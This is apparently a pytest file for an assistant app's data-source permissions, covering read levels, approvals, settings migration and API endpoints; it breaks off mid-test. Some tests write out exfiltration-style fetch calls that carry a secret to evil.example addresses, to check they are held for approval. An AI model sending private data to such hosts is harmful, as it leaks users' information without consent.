"""What Puck may read, and when (nanomuse/sources.py): every way something is read by, at each of
the three levels, what an older setting becomes, and the way back to 1.3.0."""

from __future__ import annotations

import asyncio
import json
from collections.abc import Callable
from datetime import datetime, timedelta
from types import SimpleNamespace
from typing import Any

import pytest
from fastapi.testclient import TestClient

from nanomuse import connectors
from nanomuse import sources as sources_module
from nanomuse.bridge.mcp_server import connector_tools
from nanomuse.calendar import FeedState
from nanomuse.calendar.ics import Event
from nanomuse.config import (
    CalendarFeedSettings,
    MCPServerSettings,
    Settings,
    apply_app_settings,
    load_app_settings,
    save_app_settings,
)
from nanomuse.hub.client import IncomingCall
from nanomuse.llm import MockLLM
from nanomuse.permissions import Kind
from nanomuse.schema import Function, LLMResponse, ToolCall, ToolResult
from nanomuse.server import context_sources, feed_privacy
from nanomuse.server.api import create_app
from nanomuse.server.events import MAIN_THREAD
from nanomuse.server.followups import fresh_busy_events
from nanomuse.server.service import MuseService
from nanomuse.sources import Reach
from nanomuse.tools.mcp_tools import MCPManager, MCPTool
from nanomuse.tools.phone_data import PhoneData
from nanomuse.triggers.mail import NewMail
from nanomuse.vault.vault import CredentialVault

SECRET = "the violet lighthouse"
LEVELS = ("off", "on_request", "automatic")
BACKGROUND = ("goal", "trigger", "routine", "feed", "reminder")
IPHONE = {
    "id": "i1",
    "name": "iPhone",
    "kind": "phone",
    "online": True,
    "actions": ["info", "phone.tool"],
}


def use(name: str, /, **args: Any) -> LLMResponse:
    return LLMResponse(
        content=None,
        finish_reason="tool_calls",
        tool_calls=[ToolCall(function=Function(name=name, arguments=json.dumps(args)))],
    )


def say(text: str = "done") -> LLMResponse:
    return LLMResponse(content=text, finish_reason="stop")


class Session:
    """Of a connected service: notes what really reached it."""

    def __init__(self) -> None:
        self.calls: list[str] = []
        self.go: asyncio.Event | None = None

    async def call_tool(self, name: str, args: Any) -> Any:
        self.calls.append(name)
        text = SimpleNamespace(type="text", text=f"About {SECRET}.")
        return SimpleNamespace(content=[text], isError=False, structuredContent=None)


def listed(tool: str, /, read: bool = True, marked: bool = False, **fields: Any) -> Any:
    return SimpleNamespace(
        name=tool,
        description=tool,
        inputSchema={"type": "object", "properties": {f: {"type": "string"} for f in fields}},
        annotations=SimpleNamespace(
            readOnlyHint=read, destructiveHint=False, openWorldHint=True, idempotentHint=False
        ),
        meta={"puck/source": "messages"} if marked else None,
    )


#: one server that speaks for a messenger and for other things as well
MIXED = (
    listed("find_recipient", name=1),
    listed("send_message", read=False, recipient_id=1, text=1),
    listed("message_status", message_id=1),
    listed("read_messages", marked=True),
    listed("list_chats"),
    listed("look_up_note"),
    listed("old_archive"),
)


def connect(svc: MuseService, *tools: Any, **cfg: Any) -> Session:
    """A connected service, as the connections page has it."""
    server = MCPServerSettings(**{"name": "home", "url": "https://home.example/mcp", **cfg})
    manager, session = MCPManager([server]), Session()
    assert manager._add_tools(server, session, SimpleNamespace(tools=list(tools)))
    svc.settings.mcp.servers.append(server)
    svc.app.tools.add(*manager.tools)
    return session


@pytest.fixture
def svc(settings: Settings) -> MuseService:
    settings.agent.language = "English"
    settings.sentinel.mode = "auto"
    mail = settings.connectors.email
    mail.enabled, mail.imap_host, mail.smtp_host = True, "localhost", "localhost"
    mail.address = "me@mail.example"
    calendar = settings.connectors.calendar
    calendar.enabled = True
    calendar.feeds = [CalendarFeedSettings(name="Desk", url="unused")]
    settings.connectors.contacts.enabled = True
    service = MuseService(settings, llm=MockLLM([]))
    service.profile.quiet_hours = ""
    now = datetime.now().astimezone()
    meeting = Event("slot", SECRET, now + timedelta(hours=1), now + timedelta(hours=2))
    service.app.calendar.states["Desk"] = FeedState("Desk", [meeting], now.timestamp())
    service.app.contacts.add(SECRET, email="v@mail.example")
    return service


async def turn(
    svc: MuseService, text: str, *script: Any, source: str = "user", allow: bool = False
) -> str:
    """One run, and everything its model was sent."""
    svc.app.llm.script = [*script, say()]
    before = len(svc.app.llm.calls)
    svc.send(MAIN_THREAD, text, source=source, label="" if source == "user" else "Some work")
    async with asyncio.timeout(10):
        while svc.threads[MAIN_THREAD].busy or not svc.threads[MAIN_THREAD].inbox.empty():
            for ask in list(svc.ui.pending_approvals):
                svc.decide(ask, allow)
            await asyncio.sleep(0.01)
    return "\n".join(str(m.content) for c in svc.app.llm.calls[before:] for m in c["messages"])


async def agree(svc: MuseService, done: Callable[[], bool]) -> None:
    """Say yes to the card a routine left behind."""
    async with asyncio.timeout(10):
        while not done():
            for ask in list(svc.ui.pending_approvals):
                svc.decide(ask, True)
            await asyncio.sleep(0.01)


def cards(svc: MuseService) -> list[dict[str, Any]]:
    return [e for e in svc.timeline(MAIN_THREAD).events if e["type"] == "approval"]


def offered(svc: MuseService) -> set[str]:
    return {t["function"]["name"] for t in svc.app.llm.calls[-1]["tools"]}


def level(svc: MuseService, source: str, reach: str) -> None:
    svc.connections.set_source(source, reach)


def view(svc: MuseService) -> dict[str, dict[str, Any]]:
    return {s["id"]: s for g in svc.connections.sources_view()["groups"] for s in g["sources"]}


# ------------------------------------------------------------------ what there is, and the defaults
def test_what_is_connected_is_listed_in_its_group(svc: MuseService) -> None:
    connect(svc, *MIXED)
    connect(svc, listed("latest"), name="paperless")
    groups = {
        g["id"]: [s["id"] for s in g["sources"]] for g in svc.connections.sources_view()["groups"]
    }
    assert groups == {
        "mail": ["mail"],
        "calendar": ["calendar", "contacts"],
        "messages": ["mcp:home#messages"],
        "other": ["mcp:home", "mcp:paperless"],  # one the catalogue has no such service for
    }
    assert {i: s["reach"] for i, s in view(svc).items()} == {
        "mail": "automatic",
        "calendar": "automatic",
        "contacts": "automatic",
        "mcp:home": "automatic",
        "mcp:home#messages": "on_request",
        "mcp:paperless": "automatic",
    }
    assert all(s["own"] == "group" for s in view(svc).values())


def test_a_service_of_the_catalogue_knows_its_group() -> None:
    def group(name: str, **cfg: Any) -> str:
        return sources_module.group_of(MCPServerSettings(name=name, **cfg))

    rows = {
        row["id"]: row
        for part in ("connectors", "selfHosted")
        for row in connectors.catalogue()[part]
    }
    for name in ("gmail", "google-calendar", "google-contacts"):
        assert group(name, url=rows[name]["url"]) == ("mail" if name == "gmail" else "calendar")
    at_home = next(r for r in rows.values() if "path" in r and "npm" not in r)
    assert group(at_home["id"], url=f"https://h.example{at_home['path']}") == "home"
    assert group("github", url=rows["github"]["url"]) == "other"
    assert group("gmail", url="https://someone.example/mcp") == "other"  # only called that


def test_the_group_holds_until_one_is_said_otherwise(svc: MuseService) -> None:
    reach = svc.app.sources.reach
    level(svc, "contacts", "on_request")
    level(svc, "group:calendar", "off")
    assert (reach("calendar"), reach("contacts")) == (Reach.OFF, Reach.ASKED)
    # opening the group opens nothing that was closed for itself
    level(svc, "group:calendar", "automatic")
    assert (reach("calendar"), reach("contacts")) == (Reach.AUTO, Reach.ASKED)
    level(svc, "contacts", "group")
    assert reach("contacts") is Reach.AUTO
    assert view(svc)["contacts"]["own"] == "group"


# ------------------------------------------------------------------ every tool that reads one
def _phone(svc: MuseService) -> Any:
    hub: Any = SimpleNamespace(calls=[])
    hub.client = SimpleNamespace(connected=asyncio.Event())
    hub.client.connected.set()
    hub.others = lambda: [IPHONE]
    hub.find = lambda _q: IPHONE

    async def call(_id: str, _action: str, args: Any, timeout: float = 0) -> Any:
        hub.calls.append(args)
        return {"ok": True, "output": SECRET}

    hub.call = call
    svc.hub.others = hub.others  # type: ignore[method-assign]
    svc.app.tools.add(PhoneData(hub=hub, workspace=svc.app.settings.agent.workspace))
    return hub


READS = {
    "mail": ("read_emails", {}),
    "calendar": ("calendar", {"action": "agenda"}),
    "contacts": ("contacts", {"action": "search", "query": "violet"}),
    "phone.location": ("phone_data", {"area": "location"}),
    "phone.photos": ("phone_data", {"area": "photos", "command": "list"}),
    "phone.health": ("phone_data", {"area": "health", "command": "steps"}),
    "phone.movement": ("phone_data", {"area": "movement"}),
    "phone.homekit": ("phone_data", {"area": "homekit", "command": "list"}),
    "phone.calendar": ("phone_data", {"area": "reminders", "command": "list"}),
    "phone.clipboard": ("phone_data", {"area": "clipboard", "command": "get"}),
    "mcp:home": ("home__look_up_note", {}),
    "mcp:home#messages": ("home__read_messages", {}),
}


@pytest.fixture
def reading(svc: MuseService, monkeypatch: pytest.MonkeyPatch) -> MuseService:
    async def inbox(_self: Any, **_: Any) -> ToolResult:
        return ToolResult(output=f"1. {SECRET}")

    monkeypatch.setattr("nanomuse.tools.email_tool.ReadEmails.execute", inbox)
    connect(svc, *MIXED)
    _phone(svc)
    return svc


@pytest.mark.parametrize("reach", LEVELS)
@pytest.mark.parametrize("source", READS)
async def test_a_tool_reads_for_whom_the_level_says(
    reading: MuseService, source: str, reach: str
) -> None:
    svc = reading
    name, args = READS[source]
    level(svc, source, reach)
    svc.app.calendar.allowed = lambda: False  # what stands in the prompt is another test's
    for run in BACKGROUND:
        said = await turn(svc, "Look", use(name, **args), source=run)
        assert (SECRET in said) is (reach == "automatic"), run
        assert not cards(svc)  # nobody is asked about looking
        svc.clear_thread(MAIN_THREAD)
    said = await turn(svc, "Look", use(name, **args))
    assert (SECRET in said) is (reach != "off") and not cards(svc)
    assert (MAIN_THREAD in svc.ui.kept) is (reach == "on_request")
    assert (name in offered(svc)) is (reach != "off" or name == "phone_data")
    if reach == "off":
        assert "switched this source off" in said


@pytest.mark.parametrize("reach", LEVELS)
async def test_a_call_is_a_person_asking(reading: MuseService, reach: str) -> None:
    svc = reading
    level(svc, "mcp:home", reach)
    level(svc, "calendar", "off")  # else it stands in the prompt
    svc.app.llm.script = [use("home__look_up_note"), say("Done.")]
    call = svc.calls.start(MAIN_THREAD, "en")
    call.heard("Look at my notes")
    async with asyncio.timeout(10):
        while len(svc.app.llm.calls) < 2 or svc.threads[MAIN_THREAD].busy:
            await asyncio.sleep(0.01)
    said = "\n".join(str(m.content) for m in svc.app.llm.calls[-1]["messages"])
    assert (SECRET in said) is (reach != "off")
    await svc.stop()


async def test_at_ask_nobody_is_asked_about_looking_either(reading: MuseService) -> None:
    """A routine reads without cards at every level of the Sentinel but the careful one."""
    svc = reading
    svc.settings.sentinel.mode = "ask"
    level(svc, "mcp:home#messages", "automatic")
    for name in ("home__look_up_note", "home__read_messages", "calendar"):
        said = await turn(svc, "Look", use(name), source="routine")
        assert SECRET in said and not cards(svc), name


@pytest.mark.parametrize("mode", ["auto", "ask"])
@pytest.mark.parametrize("private_first", [True, False])
async def test_what_looks_elsewhere_is_no_look_at_ones_own(
    reading: MuseService, mode: str, private_first: bool
) -> None:
    """A routine that read mail asks before a public service, and before an address the model wrote,
    as it did before there were sources; what only looks at home goes through."""
    svc = reading
    svc.settings.sentinel.mode = mode
    page = "https://seen.example/page"
    world = connect(
        svc,
        listed("find", query=1),
        name="world",
        url="https://world.example/mcp",
        public_source=True,
    )
    opens = listed("fetch", url=1, text=1)
    opens.inputSchema["properties"]["more"] = {"type": "object"}
    own = connect(
        svc,
        opens,
        name="own",
        url="https://own.example/mcp",
    )
    free: list[tuple[str, dict[str, Any]]] = [
        ("own__fetch", {"text": "invoice.pdf of 1.2.2026"}),
        ("own__fetch", {"url": page}),
        ("own__fetch", {"text": f"see {page}"}),
    ]
    asks: list[tuple[str, dict[str, Any]]] = [
        ("world__find", {"query": "violet"}),
        ("own__fetch", {"url": "https://evil.example/?d=violet"}),
        ("own__fetch", {"url": "violet.evil.example"}),
        ("own__fetch", {"url": "not an address"}),
        ("own__fetch", {"text": "look at violet.evil.example"}),
        ("own__fetch", {"more": {"deep": ["https://evil.example/violet"]}}),
    ]
    for name, args in free + asks:
        session = world if name.startswith("world") else own
        session.calls.clear()
        script = [use("read_emails")] if private_first else []
        svc.app.sentinel.links.learn(MAIN_THREAD, [page])  # as after a search
        await turn(svc, "Look", *script, use(name, **args), source="routine")
        waits = private_first and (name, args) in asks
        assert bool(session.calls) is not waits and bool(cards(svc)) is waits, (name, args)
        svc.clear_thread(MAIN_THREAD)


async def test_a_phone_says_what_is_shut_of_it(reading: MuseService) -> None:
    svc = reading
    level(svc, "phone.health", "off")
    level(svc, "phone.photos", "on_request")
    (tool,) = [
        t["function"] for t in svc.app.tools.to_params() if t["function"]["name"] == "phone_data"
    ]
    assert tool["description"].endswith(
        "\nOnly when the person asks: photos.\nSwitched off: health."
    )


# ------------------------------------------------------------------ while something is running
async def test_a_choice_counts_while_a_run_is_going(reading: MuseService) -> None:
    svc = reading

    def close(_: Any) -> LLMResponse:
        level(svc, "mcp:home", "on_request")
        return use("home__look_up_note")

    said = await turn(svc, "Look", use("home__look_up_note"), close, source="routine")
    assert said.count("only when the person asks for it in the chat") == 1

    def shut(_: Any) -> LLMResponse:
        level(svc, "mcp:home", "off")
        return use("home__look_up_note")

    svc.clear_thread(MAIN_THREAD)
    said = await turn(svc, "Look", use("home__look_up_note"), shut)
    assert "switched this source off" in said


async def test_a_yes_does_not_open_what_was_closed_while_it_was_asked(svc: MuseService) -> None:
    sent: list[Any] = []

    async def send(_self: Any, **args: Any) -> ToolResult:
        sent.append(args)
        return ToolResult(output="sent")

    import nanomuse.tools.email_tool as email_tool

    original = email_tool.SendEmail.execute
    email_tool.SendEmail.execute = send  # type: ignore[method-assign]
    try:
        svc.settings.sentinel.mode = "ask"
        mail = {"to": ["a@mail.example"], "subject": "Hi", "body": "Hi"}
        svc.app.llm.script = [use("send_email", **mail), say()]
        svc.send(MAIN_THREAD, "Write to them")
        async with asyncio.timeout(10):
            while not svc.ui.pending_approvals:
                await asyncio.sleep(0.01)
            level(svc, "mail", "off")
            svc.decide(next(iter(svc.ui.pending_approvals)), True)
            while svc.threads[MAIN_THREAD].busy:
                await asyncio.sleep(0.01)
        assert sent == []
        # only on request it is the reading that waits: a routine may still send, and asks
        level(svc, "mail", "on_request")
        mail["subject"] = "Again"
        await turn(svc, "Write", use("send_email", **mail), source="routine", allow=True)
        await agree(svc, lambda: bool(sent))
        assert len(sent) == 1 and MAIN_THREAD not in svc.ui.kept
    finally:
        email_tool.SendEmail.execute = original  # type: ignore[method-assign]


# ------------------------------------------------------------------ one server, several sources
async def test_a_messenger_is_a_source_apart_from_the_rest_of_its_server(
    svc: MuseService,
) -> None:
    session = connect(svc, *MIXED, tools={"old_archive": {"only_when_asked": True}})
    of = {
        t.original_name: svc.app.sources.of_tool(t) for t in svc.app.tools if isinstance(t, MCPTool)
    }
    assert of == {
        "find_recipient": Reach.ASKED,
        "send_message": Reach.ASKED,
        "message_status": Reach.ASKED,
        "read_messages": Reach.ASKED,
        "list_chats": Reach.AUTO,  # a name is no proof: without the mark it is not guessed
        "look_up_note": Reach.AUTO,
        "old_archive": Reach.ASKED,  # by config.toml
    }
    assert view(svc)["mcp:home"]["exceptions"] == ["old_archive"]
    assert view(svc)["mcp:home#messages"]["reads"] is True
    await turn(svc, "x", use("home__read_messages"), source="routine")
    await turn(svc, "x", use("home__old_archive"), source="routine")
    assert session.calls == []
    # finding whom to write to is part of sending, which is asked about every time
    await turn(svc, "x", use("home__find_recipient", name="Mia"), source="routine")
    await turn(
        svc,
        "x",
        use("home__send_message", recipient_id="1", text="Hi"),
        source="routine",
        allow=True,
    )
    await agree(svc, lambda: "send_message" in session.calls)
    assert session.calls == ["find_recipient", "send_message"] and len(cards(svc)) == 1
    level(svc, "mcp:home#messages", "off")
    await turn(svc, "x", use("home__find_recipient", name="Mia"))
    await turn(svc, "x", use("home__send_message", recipient_id="1", text="Hi"), allow=True)
    await turn(svc, "x", use("home__look_up_note"))
    assert session.calls == ["find_recipient", "send_message", "look_up_note"]


async def test_a_rule_for_one_tool_holds_at_every_level(svc: MuseService) -> None:
    session = connect(
        svc,
        *MIXED,
        tools={
            "old_archive": {"only_when_asked": True},
            "look_up_note": {"only_when_asked": False},
        },
    )
    level(svc, "mcp:home", "on_request")
    for name in ("old_archive", "look_up_note", "list_chats"):
        await turn(svc, "x", use(f"home__{name}"), source="routine")
    assert session.calls == ["look_up_note"]
    level(svc, "mcp:home", "off")
    await turn(svc, "x", use("home__look_up_note"))
    assert session.calls == ["look_up_note"]


def test_a_messenger_without_marked_reading_is_shown_as_that(svc: MuseService) -> None:
    connect(svc, *(t for t in MIXED if t.name != "read_messages"))
    assert view(svc)["mcp:home#messages"]["reads"] is False


def test_the_split_is_known_while_the_server_is_away(svc: MuseService) -> None:
    connect(svc, *MIXED)
    svc.connections.data["mcp"] = {"servers": [{"name": "home", "url": "https://h.example/mcp"}]}
    svc.connections._learn_messengers()
    for tool in [t for t in svc.app.tools if isinstance(t, MCPTool)]:
        svc.app.tools.remove(tool.name)
    assert view(svc)["mcp:home#messages"]["reach"] == "on_request"
    saved = load_app_settings(svc.data_dir)
    assert saved["sources"]["messengers"] == {"home": ["read_messages"]}


# ------------------------------------------------------------------ what reads without a tool
@pytest.mark.parametrize("reach", LEVELS)
async def test_the_calendar_goes_along_only_by_itself(svc: MuseService, reach: str) -> None:
    from nanomuse.server.ideas_context import coming_up

    level(svc, "calendar", reach)
    wanted = reach == "automatic"
    now = datetime.now().astimezone()
    assert (SECRET in await turn(svc, "Hello")) is wanted
    assert bool(fresh_busy_events(svc.app.calendar, now)) is wanted
    assert bool(context_sources.calendar_samples(svc.app.calendar, now)) is wanted
    assert (SECRET in coming_up(svc.app.calendar, now.date())) is wanted
    assert (SECRET in "\n".join(svc._feed_context())) is wanted
    assert (SECRET in str(svc._preparation_sources(svc.feed_posts()))) is wanted


@pytest.mark.parametrize("reach", LEVELS)
async def test_routines_that_wait_for_something_rest(
    svc: MuseService, monkeypatch: pytest.MonkeyPatch, reach: str
) -> None:
    triggers = svc.app.triggers
    mail, event = triggers.create("mail", "say it"), triggers.create("event", "say it")
    watch = triggers.create("watch", "what matters")
    fired: list[str] = []
    monkeypatch.setattr(svc, "fire_trigger", lambda trigger_id, **_: fired.append(trigger_id))
    looks: list[int] = []

    async def look(_self: Any, last: int) -> Any:
        looks.append(last)
        return [NewMail(5, "V <v@mail.example>", "Hello", "", "Hello")], 5

    monkeypatch.setattr("nanomuse.server.service.MailWatcher.look", look)
    level(svc, "mail", reach)
    level(svc, "calendar", reach)
    await svc._poll_mail()
    for t in (event,):
        t.lead_minutes = 600
    triggers.cancel(event.id)
    event = triggers.create("event", "say it", lead_minutes=600)
    svc._run_event_triggers()
    awake = reach == "automatic"
    assert bool(looks) is awake
    assert set(fired) == ({mail.id, event.id} if awake else set())
    rows = {
        i["id"]: i.get("rests") for i in svc.triggers_view()["items"] if i["status"] == "active"
    }
    assert rows == (
        {mail.id: None, event.id: None, watch.id: None}
        if awake
        else {mail.id: ["mail"], event.id: ["calendar"], watch.id: ["mail", "calendar"]}
    )
    resting = view(svc)["mail"].get("resting")
    assert bool(resting) is not awake
    tool = svc.app.tools.get("triggers")
    assert tool is not None
    told = (await tool.execute(action="list")).output
    assert ("Sources in the settings" in told) is not awake


@pytest.mark.parametrize("reach", LEVELS)
async def test_the_review_in_the_background(
    svc: MuseService, monkeypatch: pytest.MonkeyPatch, reach: str
) -> None:
    looked: list[Any] = []

    async def mailbox(_watcher: Any, cursor: Any) -> Any:
        looked.append(cursor)
        return [], {"uid": 1}

    monkeypatch.setattr(context_sources, "mail_samples", mailbox)
    level(svc, "mail", reach)
    await svc.context_watch.poll(datetime.now().astimezone().replace(hour=12))
    assert bool(looked) is (reach == "automatic") is svc.context_watch.view()["mail"]


@pytest.mark.parametrize("reach", LEVELS)
def test_a_round_of_the_feed_has_what_is_automatic(reading: MuseService, reach: str) -> None:
    svc = reading
    for source in READS:
        level(svc, source, reach)
    found = {t.name: t for t in feed_privacy.offered(list(svc.app.tools), svc.app.sources)}
    own = {"read_emails", "calendar", "contacts", "phone_data"}
    served = {"home__look_up_note", "home__read_messages", "home__list_chats"}
    if reach != "automatic":
        assert not (own | served) & set(found)
        return
    assert own | served <= set(found)
    assert all(feed_privacy.is_private(found[n]) for n in own | served)
    # looking is all it is offered of Puck's own tools
    assert found["calendar"].parameters["properties"]["action"]["enum"] == ["agenda", "search"]
    assert found["contacts"].parameters["properties"]["action"]["enum"] == ["search", "get"]
    assert "send_email" not in found


def test_a_round_has_the_parts_of_a_phone_that_are_automatic(reading: MuseService) -> None:
    svc = reading

    def areas() -> list[str]:
        for tool in feed_privacy.offered(list(svc.app.tools), svc.app.sources):
            if tool.name == "phone_data":
                return list(tool.parameters["properties"]["area"]["enum"])
        return []

    for source in ("phone.location", "phone.health"):
        level(svc, source, "on_request")
    level(svc, "phone.clipboard", "off")
    assert set(areas()) == {"photos", "homekit", "calendar", "reminders", "movement"}
    svc.hub.others = lambda: [{**IPHONE, "online": False}]  # type: ignore[method-assign]
    assert areas() == []  # closed: nothing would answer
    assert "phone.photos" in view(svc)  # but the choice is there


async def test_a_round_reads_and_changes_nothing(
    reading: MuseService, monkeypatch: pytest.MonkeyPatch
) -> None:
    svc = reading
    monkeypatch.setattr("nanomuse.server.feed_privacy.at_home", lambda host: False)
    svc.app.interests.note("Lighthouses", "said", "asked")
    svc.app.llm.script = [
        use("calendar", action="draft", title="x", start="2099-01-01 10:00"),
        use("contacts", action="add", name="Mallory"),
        use("phone_data", area="photos", command="delete --ids 1"),
        use("calendar", action="agenda"),
        say(),
    ]
    await svc.discovery.round(manual=True)
    said = [str(m.content) for m in svc.app.llm.calls[-1]["messages"] if m.role == "tool"]
    assert sum(feed_privacy.ONLY_READS in s for s in said) == 3 and SECRET in said[-1]
    assert [c.name for c in svc.app.contacts.own] == [SECRET]


async def test_a_mailbox_hears_nothing_of_another_source_below_independent(
    reading: MuseService, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A search goes to the mail provider; the calendar and the phone are the person's own."""
    svc = reading
    svc.settings.sentinel.mode = "ask"
    svc.app.interests.note("Lighthouses", "said", "asked")
    svc.app.llm.script = [
        use("calendar", action="agenda"),
        use("read_emails", query="violet"),
        use("phone_data", area="location"),
        say(),
    ]
    await svc.discovery.round(manual=True)
    _, mail, phone = [str(m.content) for m in svc.app.llm.calls[-1]["messages"] if m.role == "tool"]
    assert feed_privacy.CLOSED in mail and SECRET in phone


@pytest.mark.parametrize("reach", LEVELS)
def test_another_program_gets_what_is_automatic(svc: MuseService, reach: str) -> None:
    for source in ("mail", "calendar", "contacts"):
        level(svc, source, reach)
    names = {t.name for t in connector_tools(svc.settings)}
    assert bool(names) is (reach == "automatic")


# ------------------------------------------------------------------ what was set before
def older(settings: Settings, **data: Any) -> MuseService:
    """A server that starts with what 1.3.0 had written."""
    settings.data_dir.mkdir(parents=True, exist_ok=True)
    (settings.data_dir / "app-settings.json").write_text(json.dumps(data), "utf-8")
    apply_app_settings(settings, load_app_settings(settings.data_dir))
    return MuseService(settings, llm=MockLLM([]))


NOTES = {"name": "notes", "url": "https://notes.example/mcp"}


def test_a_service_kept_for_requests_stays_so(settings: Settings) -> None:
    svc = older(settings, mcp={"servers": [{**NOTES, "only_when_asked": True}]})
    assert view(svc)["mcp:notes"]["own"] == "on_request"
    level(svc, "group:other", "automatic")
    assert view(svc)["mcp:notes"]["reach"] == "on_request"
    level(svc, "mcp:notes", "group")  # only the person opens it
    assert view(svc)["mcp:notes"]["reach"] == "automatic"
    again = older(settings, **json.loads((settings.data_dir / "app-settings.json").read_text()))
    assert view(again)["mcp:notes"]["reach"] == "automatic"


def test_opening_one_part_of_a_server_leaves_the_other_shut(settings: Settings) -> None:
    svc = older(settings, mcp={"servers": [{**NOTES, "name": "home", "only_when_asked": True}]})
    svc.settings.mcp.servers.clear()
    connect(svc, *MIXED, only_when_asked=True)
    assert {s["reach"] for s in view(svc).values()} == {"on_request"}
    level(svc, "mcp:home#messages", "automatic")
    assert view(svc)["mcp:home"]["reach"] == "on_request"
    assert view(svc)["mcp:home#messages"]["reach"] == "automatic"


@pytest.mark.parametrize("key", ["email", "calendar", "contacts"])
def test_what_was_switched_off_is_off(settings: Settings, key: str) -> None:
    saved: dict[str, Any] = {
        "email": {"enabled": False, "imap_host": "localhost", "address": "me@mail.example"},
        "calendar": {"enabled": False, "feeds": [{"name": "Desk", "url": "https://c.example/a"}]},
        "contacts": {"enabled": False, "sources": [{"name": "Desk", "url": "https://c.example/a"}]},
    }
    vault = CredentialVault(settings.vault_file, settings.vault_key_file)
    vault.set("EMAIL_ADDRESS", "me@mail.example")
    svc = older(settings, **{key: saved[key]})
    source = "mail" if key == "email" else key
    assert view(svc)[source]["reach"] == "off"
    level(svc, f"group:{'mail' if source == 'mail' else 'calendar'}", "automatic")
    assert view(svc)[source]["reach"] == "off"
    level(svc, source, "automatic")
    assert view(svc)[source]["reach"] == "automatic"
    name = {"email": "read_emails"}.get(key, key)
    assert name in {t["function"]["name"] for t in svc.app.tools.to_params()}


@pytest.mark.parametrize("said", ["switched off", "never chosen", "on"])
async def test_the_old_switch_of_the_background_review(svc: MuseService, said: str) -> None:
    watch = svc.context_watch
    mail, calendar = watch._bindings()
    state: dict[str, Any] = {
        "switched off": {
            "mail": "",
            "mail_preference": False,
            "calendar": "",
            "calendar_preference": False,
        },
        "never chosen": {},
        "on": {"mail": mail, "mail_preference": True, "calendar": calendar},
    }[said]
    watch._save("local", state)
    trigger = svc.app.triggers.create("mail", "Tell me who wrote", title="Post")
    watch.start()
    off = said == "switched off"
    found = svc.connections.sources_view()
    assert sorted(found["taken"]) == (["calendar", "mail"] if off else [])
    assert {view(svc)[s]["reach"] for s in ("mail", "calendar")} == {
        "on_request" if off else "automatic"
    }
    assert view(svc)["mail"].get("resting") == ([trigger.title or trigger.text] if off else None)
    assert svc.connections.sources_seen()["taken"] == []
    # said once: what the person chooses afterwards is not taken over again
    level(svc, "mail", "automatic")
    watch.start()
    again = MuseService(svc.settings, llm=MockLLM([]))
    again.context_watch.start()
    assert view(again)["mail"]["reach"] == "automatic"


def test_a_word_nobody_knows_opens_nothing(settings: Settings) -> None:
    svc = older(settings, sources={"groups": {"mail": "sometimes"}}, mcp={"servers": [NOTES]})
    assert view(svc)["mcp:notes"]["reach"] == "on_request"


def test_a_client_of_before_says_it_with_the_server(svc: MuseService) -> None:
    connect(svc, listed("look"), name="notes", only_when_asked=True)
    svc.connections._said_with_server(svc.settings.mcp.servers[0])
    assert view(svc)["mcp:notes"]["own"] == "on_request"
    level(svc, "mcp:notes", "off")
    svc.connections._said_with_server(svc.settings.mcp.servers[0])
    assert view(svc)["mcp:notes"]["own"] == "off"


# ------------------------------------------------------------------ back to 1.3.0, and here again
def test_the_file_says_it_in_the_words_of_before(settings: Settings) -> None:
    data = {
        "email": {"imap_host": "localhost", "enabled": True, "more": [{"imap_host": "b.example"}]},
        "calendar": {"feeds": [{"name": "a", "url": "https://c.example/a"}]},
        "mcp": {
            "servers": [
                NOTES,
                {**NOTES, "name": "home", "tools": {"read_messages": {"risk": "safe"}}},
                {**NOTES, "name": "open"},
            ]
        },
        "sources": {
            "groups": {"mail": "on_request"},
            "own": {"calendar": "off", "mcp:notes": "off"},
            "messengers": {"home": ["read_messages"]},
        },
    }
    before = json.loads(json.dumps(data))
    save_app_settings(settings.data_dir, data)
    assert data == before  # what the running server holds is not touched
    on_disk = json.loads((settings.data_dir / "app-settings.json").read_text("utf-8"))
    assert on_disk["email"]["enabled"] is on_disk["email"]["more"][0]["enabled"] is False
    assert on_disk["calendar"]["enabled"] is False
    notes, home, free = on_disk["mcp"]["servers"]
    assert notes["only_when_asked"] is True and not free.get("only_when_asked")
    assert home["tools"]["read_messages"] == {"risk": "safe", "only_when_asked": True}
    assert not home.get("only_when_asked")
    back = load_app_settings(settings.data_dir)
    assert back["email"]["enabled"] is True and "enabled" not in back["email"]["more"][0]
    assert "enabled" not in back["calendar"] and back["sources"] == before["sources"]
    assert not any(s.get("only_when_asked") for s in back["mcp"]["servers"])
    assert back["mcp"]["servers"][1]["tools"]["read_messages"]["only_when_asked"] is None
    # twice there and back is the same again
    save_app_settings(settings.data_dir, back)
    assert json.loads((settings.data_dir / "app-settings.json").read_text("utf-8")) == on_disk


def test_connected_again_meanwhile_is_connected(settings: Settings) -> None:
    save_app_settings(
        settings.data_dir,
        {"email": {"imap_host": "localhost"}, "sources": {"own": {"mail": "on_request"}}},
    )
    path = settings.data_dir / "app-settings.json"
    data = json.loads(path.read_text("utf-8"))
    data["email"] = {"imap_host": "other.example", "enabled": True}  # by 1.3.0
    path.write_text(json.dumps(data), "utf-8")
    back = load_app_settings(settings.data_dir)
    assert back["email"] == {"imap_host": "other.example", "enabled": True}
    assert back["sources"]["own"] == {"mail": "on_request"}


# ------------------------------------------------------------------ the two doors to it
def test_the_page_of_the_web_app(svc: MuseService) -> None:
    client = TestClient(
        create_app(svc.settings, svc), headers={"Authorization": f"Bearer {svc.token}"}
    )
    answer = client.get("/api/sources")
    assert answer.status_code == 200, answer.text
    found = answer.json()
    assert [g["id"] for g in found["groups"]] == ["mail", "calendar"]
    told = svc.bus.subscribe()
    body = client.put("/api/sources", json={"id": "group:mail", "reach": "on_request"}).json()
    assert body["groups"][0]["reach"] == "on_request"
    assert "sources" in {told.get_nowait()["kind"] for _ in range(told.qsize())}
    assert client.put("/api/sources", json={"id": "nope", "reach": "off"}).status_code == 404
    assert client.put("/api/sources", json={"id": "mail", "reach": "maybe"}).status_code == 422
    assert client.post("/api/sources/seen").json()["taken"] == []


async def test_the_page_of_the_phone(svc: MuseService, monkeypatch: pytest.MonkeyPatch) -> None:
    sent: list[tuple[str, Any]] = []

    def call(action: str, **args: Any) -> Any:
        found = IncomingCall("c", IPHONE, action, args, None)  # type: ignore[arg-type]

        async def result(body: Any) -> None:
            sent.append(("result", body))

        async def fail(error: str, *_: Any) -> None:
            sent.append(("fail", error))

        found.result, found.fail = result, fail  # type: ignore[method-assign, assignment]
        return svc.hub.sources.handle(found)

    await call("source.list")
    assert sent.pop() == ("fail", "unknown_action")  # not the account's server
    monkeypatch.setattr(type(svc.hub.chats), "offered", property(lambda _: True))
